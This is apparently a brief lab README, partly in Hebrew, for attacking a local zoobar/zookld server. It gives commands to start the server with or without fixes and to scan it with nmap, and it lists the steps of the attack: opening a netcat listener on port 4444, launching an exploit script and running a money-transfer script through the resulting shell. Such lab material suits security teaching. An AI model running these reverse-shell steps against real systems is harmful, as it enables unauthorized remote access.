video link : https://drive.google.com/file/d/1zj4N5VY85_1OY1s7py_TcnoeMc6nZVYX/view?usp=sharing

1. הפעלת השרת ללא הגנות:
  במצב זה, כל האקספלויטים יעבדו.
  sudo ./zookld 8080
  
2. הפעלת השרת עם הגנות:

sudo ZOOBAR_FIX_RCE=1 ZOOBAR_FIX_SOCKET=1 ZOOBAR_FIX_ALIASING=1 ./zookld 8080

nmap scan : nmap -sV localhost -p 8080

start netcat listener : nc -lvp 4444

start hack script : python3 launch_hack.py

in listener terminal : print_money.py
